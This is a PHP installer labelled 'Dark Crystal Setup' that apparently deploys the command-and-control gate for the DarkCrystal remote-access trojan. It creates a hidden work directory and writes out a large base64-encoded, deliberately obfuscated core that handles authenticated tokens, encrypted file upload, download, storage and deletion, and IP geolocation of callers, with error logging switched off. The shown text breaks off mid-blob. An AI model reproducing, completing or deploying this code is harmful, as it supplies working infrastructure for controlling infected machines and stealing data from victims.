<?php
/*
 * Dark Crystal Setup — server installer
 * Writes dc.php (main gate + guard) and the L1nc0In.php compatibility shim,
 * work directory, htaccess, index stubs, then removes itself.
 */

error_reporting(0);
ini_set('display_errors', '0');
ini_set('log_errors', '0');

date_default_timezone_set('Europe/London');

function dc_chmod644($path, $content)
{
    file_put_contents($path, $content);
    @chmod($path, 0644);
}

/* random work directory name */
$dc_words_a = array('dokatka', 'dildo', 'vrot', 'minet', 'danik', 'dildarik', 'kabel');
$dc_words_b = array('ebalan', 'tupoi', 'ebal', 'eblan', 'debil', 'idiot', 'kuchunga');
$dc_folder  = $dc_words_a[array_rand($dc_words_a)] . $dc_words_b[array_rand($dc_words_b)] . substr(md5(uniqid()), 0, 4);

/*
 * Gate core — protocol code, unchanged except two installer placeholders:
 *   REPLACEMDPASS     -> md5 of the installer password (AES key material)
 *   REPLACEFOLDERNAME -> work directory name
 */
$dc_src = 'ZnVuY3Rpb24gXzQ3OTA5NzgzMigkaSl7JGE9QXJyYXkoIkFFUy0xOTItT0ZCIiwiU0VSVkVSX05BTUUiLCJBRVMtMTkyLU9GQiIsIlNFUlZFUl9OQU1FIiwnRXVyb3BlL0xvbmRvbicsJ2Rpc3BsYXlfZXJyb3JzJywnbG9nX2Vycm9ycycsJ3VwbG9hZF9tYXhfZmlsZXNpemUnLCcxNTAwMDBNJywncG9zdF9tYXhfc2l6ZScsJzE1MDAwME0nLCdtYXhfaW5wdXRfdGltZScsJ21heF9leGVjdXRpb25fdGltZScsIlJFUExBQ0VNRFBBU1MiLCJEQ093bmVkIiwiUkVQTEFDRUZPTERFUk5BTUUiLCJjNWRkYzcxMTViY2YzZjcxZGEyNzg1MjA2NGZiNjRhZWM3YzhiNjNmIiwiLSIsIlNFUlZFUl9OQU1FIiwiZ2V0dG9rZW4iLCJTRVJWRVJfTkFNRSIsImdldHRva2VuIiwiU0VSVkVSX05BTUUiLCdIVFRQX0NMSUVOVF9JUCcsJ0hUVFBfQ0xJRU5UX0lQJywnSFRUUF9YX0ZPUldBUkRFRF9GT1InLCdIVFRQX1hfRk9SV0FSREVEX0ZPUicsJ1JFTU9URV9BRERSJywiU0VSVkVSX05BTUUiLCJ0b2tlbiIsIlNFUlZFUl9OQU1FIiwidGtuIiwiU0VSVkVSX05BTUUiLCJ0b2tlbl91aWQiLCJTRVJWRVJfTkFNRSIsInN0YXR1cyIsIlNFUlZFUl9OQU1FIiwiT0siLCJTRVJWRVJfTkFNRSIsIndvcmtkaXIiLCJTRVJWRVJfTkFNRSIsImlwaW5mbyIsImh0dHA6Ly93d3cuZ2VvcGx1Z2luLm5ldC9qc29uLmdwP2lwPSIsIlNFUlZFUl9OQU1FIiwic3RhdHVzIiwiU0VSVkVSX05BTUUiLCJXUk9ORyIsIlNFUlZFUl9OQU1FIiwiU0VSVkVSX05BTUUiLCJ2YWwiLCJTRVJWRVJfTkFNRSIsInBhc3N3b3JkIiwiU0VSVkVSX05BTUUiLCJwYXNzd29yZCIsIlNFUlZFUl9OQU1FIiwic3RhdHVzIiwiU0VSVkVSX05BTUUiLCJPSyIsIlNFUlZFUl9OQU1FIiwid29ya2RpciIsIlNFUlZFUl9OQU1FIiwidG9rZW4iLCJTRVJWRVJfTkFNRSIsInRrbiIsIlNFUlZFUl9OQU1FIiwic3RhdHVzIiwiU0VSVkVSX05BTUUiLCJXUk9ORyIsIlNFUlZFUl9OQU1FIiwiU0VSVkVSX05BTUUiLCJ2YWwiLCJTRVJWRVJfTkFNRSIsInRva2VuIiwiU0VSVkVSX05BTUUiLCJ0b2tlbiIsIlNFUlZFUl9OQU1FIiwidG9rZW4iLCJTRVJWRVJfTkFNRSIsInRrbiIsIlNFUlZFUl9OQU1FIiwidG9rZW5fdWlkIiwiU0VSVkVSX05BTUUiLCJnZXRkYXRhIiwiU0VSVkVSX05BTUUiLCJnZXRkYXRhIiwiU0VSVkVSX05BTUUiLCJuYW1lIiwiLiIsIiIsIlNFUlZFUl9OQU1FIiwiZXh0ZW5zaW9uIiwiU0VSVkVSX05BTUUiLCJ0b2tlbl91aWQiLCJwaHAiLCJodG1sIiwiaHRtIiwiaHRhY2Nlc3MiLCJ4aHRtbCIsIm1odG1sIiwibWh0bSIsIm1odCIsImpzIiwiU0VSVkVSX05BTUUiLCJTRVJWRVJfTkFNRSIsIi8iLCJTRVJWRVJfTkFNRSIsInNldGRhdGEiLCJTRVJWRVJfTkFNRSIsInNldGRhdGEiLCJTRVJWRVJfTkFNRSIsIm5hbWUiLCIuIiwiIiwiU0VSVkVSX05BTUUiLCJleHRlbnNpb24iLCJTRVJWRVJfTkFNRSIsImRhdGEiLCJTRVJWRVJfTkFNRSIsInRva2VuX3VpZCIsInBocCIsImh0bWwiLCJodG0iLCJodGFjY2VzcyIsInhodG1sIiwibWh0bWwiLCJtaHRtIiwibWh0IiwianMiLCIvIiwiU0VSVkVSX05BTUUiLCJkb3dubG9hZHNhZmVmaWxlX25hbWUiLCJTRVJWRVJfTkFNRSIsImRvd25sb2Fkc2FmZWZpbGVfbmFtZSIsJ2V4dGVuc2lvbicsInBocCIsImh0bWwiLCJodG0iLCJodGFjY2VzcyIsInhodG1sIiwibWh0bWwiLCJtaHRtIiwibWh0IiwianMiLCIvIiwiU0VSVkVSX05BTUUiLCJ1cGxvYWRzYWZlZmlsZV9uYW1lIiwiU0VSVkVSX05BTUUiLCJ1cGxvYWRzYWZlZmlsZV9uYW1lIiwnZXh0ZW5zaW9uJywidG1wX25hbWUiLCJwaHAiLCJodG1sIiwiaHRtIiwiaHRhY2Nlc3MiLCJ4aHRtbCIsIm1odG1sIiwibWh0bSIsIm1odCIsImpzIiwiLyIsIlNFUlZFUl9OQU1FIiwidXBsb2FkZmlsZV9uYW1lIiwiU0VSVkVSX05BTUUiLCJ1cGxvYWRmaWxlX25hbWUiLCdleHRlbnNpb24nLCJwaHAiLCJodG1sIiwiaHRtIiwiaHRhY2Nlc3MiLCJ4aHRtbCIsIm1odG1sIiwibWh0bSIsIm1odCIsImpzIiwidG1wX25hbWUiLCIvIiwiU0VSVkVSX05BTUUiLCJhZGRkYXRhIiwiU0VSVkVSX05BTUUiLCJhZGRkYXRhIiwiU0VSVkVSX05BTUUiLCJuYW1lIiwiLiIsIiIsIlNFUlZFUl9OQU1FIiwiZXh0ZW5zaW9uIiwiU0VSVkVSX05BTUUiLCJkYXRhIiwiU0VSVkVSX05BTUUiLCJ0b2tlbl91aWQiLCJwaHAiLCJodG1sIiwiaHRtIiwiaHRhY2Nlc3MiLCJ4aHRtbCIsIm1odG1sIiwibWh0bSIsIm1odCIsImpzIiwiLyIsIi8iLCJTRVJWRVJfTkFNRSIsImdldGFsbGJ5ZXh0IiwiU0VSVkVSX05BTUUiLCJnZXRhbGxieWV4dCIsIlNFUlZFUl9OQU1FIiwiZXh0ZW5zaW9uIiwiU0VSVkVSX05BTUUiLCJnZXRkYXRhIiwiU0VSVkVSX05BTUUiLCJhZGRpdGlvbmFsZGF0YSIsInBocCIsImh0bWwiLCJodG0iLCJodGFjY2VzcyIsInhodG1sIiwibWh0bWwiLCJtaHRtIiwibWh0IiwianMiLCIvKiIsIlNFUlZFUl9OQU1FIiwibmFtZSIsIlNFUlZFUl9OQU1FIiwiZGF0YSIsIlNFUlZFUl9OQU1FIiwibGFzdG1vZGlmaWNhdGlvbnRpbWUiLCJkLm0tSDppIiwiU0VSVkVSX05BTUUiLCJub3d0aW1lIiwiZC5tLUg6aSIsIlNFUlZFUl9OQU1FIiwiYWRkaXRpb25hbGRhdGEiLCJTRVJWRVJfTkFNRSIsIi8iLCJTRVJWRVJfTkFNRSIsImRlbGFsbGJ5bmFtZSIsIlNFUlZFUl9OQU1FIiwiZGVsYWxsYnluYW1lIiwiU0VSVkVSX05BTUUiLCJuYW1lIiwiLyIsIioiKTtyZXR1cm4gJGFbJGldO30gPz48P3BocCBmdW5jdGlvbiBsXygkXywkX18pe3JldHVybiBvcGVuc3NsX2VuY3J5cHQoJF8sXzQ3OTA5NzgzMigwKSwkX18sJF9fXz1yb3VuZCgwKSwkX1NFUlZFUltfNDc5MDk3ODMyKDEpXSk7fWZ1bmN0aW9uIGxfXygkXywkX19fXyl7cmV0dXJuIG9wZW5zc2xfZGVjcnlwdCgkXyxfNDc5MDk3ODMyKDIpLCRfX19fLCRfX189cm91bmQoMCksJF9TRVJWRVJbXzQ3OTA5NzgzMigzKV0pO31kYXRlX2RlZmF1bHRfdGltZXpvbmVfc2V0KF80NzkwOTc4MzIoNCkpO2Vycm9yX3JlcG9ydGluZyhyb3VuZCgwKSk7aW5pX3NldChfNDc5MDk3ODMyKDUpLHJvdW5kKDApKTtpbmlfc2V0KF80NzkwOTc4MzIoNikscm91bmQoMCkpO2luaV9zZXQoXzQ3OTA5NzgzMig3KSxfNDc5MDk3ODMyKDgpKTtpbmlfc2V0KF80NzkwOTc4MzIoOSksXzQ3OTA5NzgzMigxMCkpO2luaV9zZXQoXzQ3OTA5NzgzMigxMSkscm91bmQoMCszMDApKTtpbmlfc2V0KF80NzkwOTc4MzIoMTIpLHJvdW5kKDArNzUrNzUrNzUrNzUpKTskX19fX189c2hhMShfNDc5MDk3ODMyKDEzKSk7JF9fX19fXz1fNDc5MDk3ODMyKDE0KTskX19fX19fXz1fNDc5MDk3ODMyKDE1KTskX19fX19fX189XzQ3OTA5NzgzMigxNik7JF9fX19fX19fXz1fNDc5MDk3ODMyKDE3KTtpZihpc3NldCgkX0dFVFttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigxOCldIC5fNDc5MDk3ODMyKDE5KSldKSl7aWYoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMjApXSAuXzQ3OTA5NzgzMigyMSkpXT09IG1kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDIyKV0pKXskX19fX19fX19fXz1yYW5kKHJvdW5kKDArMjAwMCsyMDAwKzIwMDArMjAwMCsyMDAwKSxyb3VuZCgwKzE5OTk5LjgrMTk5OTkuOCsxOTk5OS44KzE5OTk5LjgrMTk5OTkuOCkpO3doaWxlKHRydWUpe2lmKCgkX19fX19fX19fXyVyb3VuZCgwKzIpKT09IHJvdW5kKDArMSkpYnJlYWs7JF9fX19fX19fX189cmFuZChyb3VuZCgwKzIwMDArMjAwMCsyMDAwKzIwMDArMjAwMCkscm91bmQoMCsyNDk5OS43NSsyNDk5OS43NSsyNDk5OS43NSsyNDk5OS43NSkpO31pZighZW1wdHkoJF9TRVJWRVJbXzQ3OTA5NzgzMigyMyldKSl7JF9fX19fX19fX19fPSRfU0VSVkVSW180NzkwOTc4MzIoMjQpXTt9ZWxzZWlmKCFlbXB0eSgkX1NFUlZFUltfNDc5MDk3ODMyKDI1KV0pKXskX19fX19fX19fX189JF9TRVJWRVJbXzQ3OTA5NzgzMigyNildO31lbHNleyRfX19fX19fX19fXz0kX1NFUlZFUltfNDc5MDk3ODMyKDI3KV07fSRfX19fX19fX19fX19bbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMjgpXSAuXzQ3OTA5NzgzMigyOSkpXT0kX19fX19fX19fXyAuY3JjMzIoJF9fX19fXyAuJF9fX19fIC4kX19fX19fX18pIC5zaGExKCRfU0VSVkVSW180NzkwOTc4MzIoMzApXSAuXzQ3OTA5NzgzMigzMSkgLmJhc2U2NF9kZWNvZGUoc3RycmV2KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDMyKV0gLl80NzkwOTc4MzIoMzMpKV0pKSk7JF9fX19fX19fX19fX1ttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigzNCldIC5fNDc5MDk3ODMyKDM1KSldPW1kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDM2KV0gLl80NzkwOTc4MzIoMzcpKTskX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDM4KV0gLl80NzkwOTc4MzIoMzkpKV09c3RycmV2KGJhc2U2NF9lbmNvZGUoc3RycmV2KCRfX19fX19fKSkpOyRfX19fX19fX19fX19bbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoNDApXSAuXzQ3OTA5NzgzMig0MSkpXT1zdHJyZXYoYmFzZTY0X2VuY29kZShzdHJyZXYoZmlsZV9nZXRfY29udGVudHMoXzQ3OTA5NzgzMig0MikgLiRfX19fX19fX19fXykpKSk7fWVsc2V7JF9fX19fX19fX19fX1ttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMig0MyldIC5fNDc5MDk3ODMyKDQ0KSldPW1kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDQ1KV0gLl80NzkwOTc4MzIoNDYpKTt9JF9fX19fX19fX19fX189cmFuZChyb3VuZCgwKzEpLHJvdW5kKDArMyszKzMrMyszKSk7Zm9yKCRfX19fX19fX19fX19fXz1yb3VuZCgwKTskX19fX19fX19fX19fX188JF9fX19fX19fX19fX187JF9fX19fX19fX19fX19fKyspeyRfX19fX19fX19fX19fX189bWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoNDcpXSAuJF9fX19fX19fX19fX18pO2lmKGFycmF5X2tleV9leGlzdHMoJF9fX19fX19fX19fX19fXywkX19fX19fX19fX19fKSljb250aW51ZTskX19fX19fX19fX19fWyRfX19fX19fX19fX19fX19dPW1kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDQ4KV0gLl80NzkwOTc4MzIoNDkpIC4kX19fX19fX19fX19fXyk7fWVjaG8oc3RycmV2KGJhc2U2NF9lbmNvZGUoanNvbl9lbmNvZGUoJF9fX19fX19fX19fXykpKSk7cmV0dXJuO31lbHNlaWYoaXNzZXQoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoNTApXSAuXzQ3OTA5NzgzMig1MSkpXSkpe2lmKCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDUyKV0gLl80NzkwOTc4MzIoNTMpKV09PSAkX19fX18peyRfX19fX19fX19fPXJhbmQocm91bmQoMCszMzMzLjMzMzMzMzMzMzMrMzMzMy4zMzMzMzMzMzMzKzMzMzMuMzMzMzMzMzMzMykscm91bmQoMCsxOTk5OS44KzE5OTk5LjgrMTk5OTkuOCsxOTk5OS44KzE5OTk5LjgpKTt3aGlsZSh0cnVlKXtpZigoJF9fX19fX19fX18lcm91bmQoMCswLjY2NjY2NjY2NjY2NjY3KzAuNjY2NjY2NjY2NjY2NjcrMC42NjY2NjY2NjY2NjY2NykpPT0gcm91bmQoMCswLjIrMC4yKzAuMiswLjIrMC4yKSlicmVhazskX19fX19fX19fXz1yYW5kKHJvdW5kKDArMjUwMCsyNTAwKzI1MDArMjUwMCkscm91bmQoMCs5OTk5OSkpO30kX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDU0KV0gLl80NzkwOTc4MzIoNTUpKV09bWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoNTYpXSAuXzQ3OTA5NzgzMig1NykpOyRfX19fX19fX19fX19bbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoNTgpXSAuXzQ3OTA5NzgzMig1OSkpXT1zdHJyZXYoYmFzZTY0X2VuY29kZShzdHJyZXYoJF9fX19fX18pKSk7JF9fX19fX19fX19fX1ttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMig2MCldIC5fNDc5MDk3ODMyKDYxKSldPSRfX19fX19fX19fIC5jcmMzMigkX19fX19fIC4kX19fX18gLiRfX19fX19fXykgLnNoYTEoJF9TRVJWRVJbXzQ3OTA5NzgzMig2MildIC5fNDc5MDk3ODMyKDYzKSk7fWVsc2V7JF9fX19fX19fX19fX1ttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMig2NCldIC5fNDc5MDk3ODMyKDY1KSldPW1kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDY2KV0gLl80NzkwOTc4MzIoNjcpKTt9JF9fX19fX19fX19fX189cmFuZChyb3VuZCgwKzAuMzMzMzMzMzMzMzMzMzMrMC4zMzMzMzMzMzMzMzMzMyswLjMzMzMzMzMzMzMzMzMzKSxyb3VuZCgwKzUrNSs1KSk7Zm9yKCRfX19fX19fX19fX19fXz1yb3VuZCgwKTskX19fX19fX19fX19fX188JF9fX19fX19fX19fX187JF9fX19fX19fX19fX19fKyspeyRfX19fX19fX19fX19fX189bWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoNjgpXSAuJF9fX19fX19fX19fX18pO2lmKGFycmF5X2tleV9leGlzdHMoJF9fX19fX19fX19fX19fXywkX19fX19fX19fX19fKSljb250aW51ZTskX19fX19fX19fX19fWyRfX19fX19fX19fX19fX19dPW1kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDY5KV0gLl80NzkwOTc4MzIoNzApIC4kX19fX19fX19fX19fXyk7fWVjaG8oc3RycmV2KGJhc2U2NF9lbmNvZGUoanNvbl9lbmNvZGUoJF9fX19fX19fX19fXykpKSk7cmV0dXJuO30kX19fX19fX19fX19fX19fXz1mYWxzZTtpZihpc3NldCgkX0dFVFttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMig3MSldIC5fNDc5MDk3ODMyKDcyKSldKSl7aWYoKGludHZhbChzdWJzdHIoYmFzZTY0X2RlY29kZShzdHJyZXYoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoNzMpXSAuXzQ3OTA5NzgzMig3NCkpXSkpLHJvdW5kKDApLHJvdW5kKDArNSkpKSVyb3VuZCgwKzErMSkpPT0gcm91bmQoMCswLjUrMC41KSl7JF9fX19fX19fX19fX19fX189dHJ1ZTt9ZWxzZWlmKHN1YnN0cihiYXNlNjRfZGVjb2RlKHN0cnJldigkX0dFVFttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMig3NSldIC5fNDc5MDk3ODMyKDc2KSldKSkscm91bmQoMCsxKzErMSsxKzEpKT09IGNyYzMyKCRfX19fX18gLiRfX19fXyAuJF9fX19fX19fKSAuc2hhMSgkX1NFUlZFUltfNDc5MDk3ODMyKDc3KV0gLl80NzkwOTc4MzIoNzgpIC5zaGExKGJhc2U2NF9kZWNvZGUoc3RycmV2KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDc5KV0gLl80NzkwOTc4MzIoODApKV0pKSkpKXskX19fX19fX19fX19fX19fXz1mYWxzZTt9ZWxzZXtyZXR1cm47fX1lbHNle3JldHVybjt9aWYoIWVtcHR5KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDgxKV0gLl80NzkwOTc4MzIoODIpKV0pKXskX19fX19fX19fX19fPWFycmF5KCk7JF9fX19fX19fX19fX19fX19fPWpzb25fZGVjb2RlKGJhc2U2NF9kZWNvZGUoc3RycmV2KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDgzKV0gLl80NzkwOTc4MzIoODQpKV0pKSx0cnVlKTtmb3JlYWNoKCRfX19fX19fX19fX19fX19fXyBhcyAkX19fX19fX19fX19fX19fX19fKXskX19fX19fX19fX19fX19fX19fXz0kX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDg1KV0gLl80NzkwOTc4MzIoODYpKV07JF9fX19fX19fX19fX19fX19fX19fPXN0cl9yZXBsYWNlKF80NzkwOTc4MzIoODcpLF80NzkwOTc4MzIoODgpLCRfX19fX19fX19fX19fX19fX19bbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoODkpXSAuXzQ3OTA5NzgzMig5MCkpXSk7aWYoISRfX19fX19fX19fX19fX19fKXtpZihzaGExKCRfX19fX19fX19fX19fX19fX19fKSE9IGJhc2U2NF9kZWNvZGUoc3RycmV2KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDkxKV0gLl80NzkwOTc4MzIoOTIpKV0pKSl7cmV0dXJuO319aWYoJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoOTMpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoOTQpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoOTUpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoOTYpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoOTcpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoOTgpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoOTkpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTAwKW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDEwMSkpY29udGludWU7JF9fX19fX19fX19fX1ttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigxMDIpXSAuJF9fX19fX19fX19fX19fX19fX18pXVttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigxMDMpXSAuJF9fX19fX19fX19fX19fX19fX19fKV09YmFzZTY0X2VuY29kZShsX18oZmlsZV9nZXRfY29udGVudHMoJF9fX19fX18gLl80NzkwOTc4MzIoMTA0KSAuJF9fX19fX19fX19fX19fX19fX18gLiRfX19fX19fX18gLiRfX19fX19fX19fX19fX19fX19fXyksbWQ1KCRfX19fX19fX19fX19fX19fX19fIC5jcmMzMigkX19fX19fIC4kX19fX18gLiRfX19fX19fXykpKSk7fWVjaG8oc3RycmV2KGJhc2U2NF9lbmNvZGUoanNvbl9lbmNvZGUoJF9fX19fX19fX19fXykpKSk7fWlmKCFlbXB0eSgkX0dFVFttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigxMDUpXSAuXzQ3OTA5NzgzMigxMDYpKV0pKXskX19fX19fX19fX19fX19fX19fX19fPWpzb25fZGVjb2RlKGJhc2U2NF9kZWNvZGUoc3RycmV2KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDEwNyldIC5fNDc5MDk3ODMyKDEwOCkpXSkpLHRydWUpO2ZvcmVhY2goJF9fX19fX19fX19fX19fX19fX19fXyBhcyAkX19fX19fX19fX19fX19fX19fKXskX19fX19fX19fX19fX19fX19fXz0kX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDEwOSldIC5fNDc5MDk3ODMyKDExMCkpXTskX19fX19fX19fX19fX19fX19fX189c3RyX3JlcGxhY2UoXzQ3OTA5NzgzMigxMTEpLF80NzkwOTc4MzIoMTEyKSwkX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDExMyldIC5fNDc5MDk3ODMyKDExNCkpXSk7JF9fX19fX19fX19fX19fX19fX19fX189YmFzZTY0X2RlY29kZSgkX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDExNSldIC5fNDc5MDk3ODMyKDExNikpXSk7aWYoISRfX19fX19fX19fX19fX19fKXtpZihzaGExKCRfX19fX19fX19fX19fX19fX19fKSE9IGJhc2U2NF9kZWNvZGUoc3RycmV2KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDExNyldIC5fNDc5MDk3ODMyKDExOCkpXSkpb3Igc3RybGVuKCRfX19fX19fX19fX19fX19fX19fKSE9IHJvdW5kKDArMjArMjApb3Igc3RybGVuKCRfX19fX19fX19fX19fX19fX19fXykhPSByb3VuZCgwKzEzLjMzMzMzMzMzMzMzMysxMy4zMzMzMzMzMzMzMzMrMTMuMzMzMzMzMzMzMzMzKSl7cmV0dXJuO319aWYoIWN0eXBlX3ByaW50KCRfX19fX19fX19fX19fX19fX19fXylvciFjdHlwZV9wcmludCgkX19fX19fX19fX19fX19fX19fXylvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxMTkpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTIwKW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDEyMSlvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxMjIpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTIzKW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDEyNClvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxMjUpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTI2KW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDEyNykpY29udGludWU7ZmlsZV9wdXRfY29udGVudHMoJF9fX19fX18gLl80NzkwOTc4MzIoMTI4KSAuJF9fX19fX19fX19fX19fX19fX18gLiRfX19fX19fX18gLiRfX19fX19fX19fX19fX19fX19fXyxsXygkX19fX19fX19fX19fX19fX19fX19fXyxtZDUoJF9fX19fX19fX19fX19fX19fX18gLmNyYzMyKCRfX19fX18gLiRfX19fXyAuJF9fX19fX19fKSkpKTt9fWlmKCFlbXB0eSgkX0dFVFttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigxMjkpXSAuXzQ3OTA5NzgzMigxMzApKV0pKXskX19fX19fX19fX19fX19fX19fX19fX189YmFzZTY0X2RlY29kZShzdHJyZXYoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMTMxKV0gLl80NzkwOTc4MzIoMTMyKSldKSk7JF9fX19fX19fX19fX19fX19fX19fX19fXz1wYXRoaW5mbygkX19fX19fX19fX19fX19fX19fX19fX18pW180NzkwOTc4MzIoMTMzKV07aWYoJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBudWxsKXskX19fX19fX19fX19fX19fX19fX19fX19fPWV4cGxvZGUoJF9fX19fX19fXywkX19fX19fX19fX19fX19fX19fX19fX18pW3JvdW5kKDArMC4yNSswLjI1KzAuMjUrMC4yNSldO31pZigkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTM0KW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxMzUpb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDEzNilvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTM3KW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxMzgpb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDEzOSlvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTQwKW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxNDEpb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE0MikpcmV0dXJuO2VjaG8obF9fKGZpbGVfZ2V0X2NvbnRlbnRzKCRfX19fX19fIC5fNDc5MDk3ODMyKDE0MykgLiRfX19fX19fX19fX19fX19fX19fX19fXyksbWQ1KCRfX19fX19fX19fX19fX19fX19fX19fXyAuY3JjMzIoJF9fX19fXyAuJF9fX19fIC4kX19fX19fX18pKSkpO31pZighZW1wdHkoJF9QT1NUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDE0NCldIC5fNDc5MDk3ODMyKDE0NSkpXSkpeyRfX19fX19fX19fX19fX19fX19fX19fXz1iYXNlNjRfZGVjb2RlKHN0cnJldigkX1BPU1RbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMTQ2KV0gLl80NzkwOTc4MzIoMTQ3KSldKSk7JF9fX19fX19fX19fX19fX19fX19fX19fXz1wYXRoaW5mbygkX19fX19fX19fX19fX19fX19fX19fX18pW180NzkwOTc4MzIoMTQ4KV07aWYoJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBudWxsKXskX19fX19fX19fX19fX19fX19fX19fX19fPWV4cGxvZGUoJF9fX19fX19fXywkX19fX19fX19fX19fX19fX19fX19fX18pW3JvdW5kKDArMC4zMzMzMzMzMzMzMzMzMyswLjMzMzMzMzMzMzMzMzMzKzAuMzMzMzMzMzMzMzMzMzMpXTt9JF9fX19fX19fX19fX19fX19fX19fX189ZmlsZV9nZXRfY29udGVudHMoJF9GSUxFU1ttZDUoJF9fX19fX19fX19fX19fX19fX19fX19fKV1bXzQ3OTA5NzgzMigxNDkpXSk7aWYoIWN0eXBlX3ByaW50KCRfX19fX19fX19fX19fX19fX19fX19fXylvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTUwKW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxNTEpb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE1MilvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTUzKW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxNTQpb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE1NSlvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTU2KW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxNTcpb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE1OCkpcmV0dXJuO2ZpbGVfcHV0X2NvbnRlbnRzKCRfX19fX19fIC5fNDc5MDk3ODMyKDE1OSkgLiRfX19fX19fX19fX19fX19fX19fX19fXyxsXygkX19fX19fX19fX19fX19fX19fX19fXyxtZDUoJF9fX19f